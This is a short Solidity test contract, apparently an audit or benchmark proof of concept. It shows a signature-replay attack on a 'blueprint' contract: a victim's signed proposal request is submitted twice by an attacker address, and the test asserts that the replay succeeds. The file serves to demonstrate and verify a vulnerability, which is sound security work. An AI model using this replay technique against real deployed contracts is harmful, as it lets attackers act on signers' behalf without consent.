// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_394_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = keccak256("replay-proposal-project");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // First submission succeeds and creates the project for the victim.
        vm.prank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);
        assertTrue(req1 != bytes32(0), "first call failed");

        // Replay the identical signature/params; assert the harmful replay succeeds.
        vm.prank(attacker);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);
        assertTrue(req2 != bytes32(0), "replay failed");
    }
}
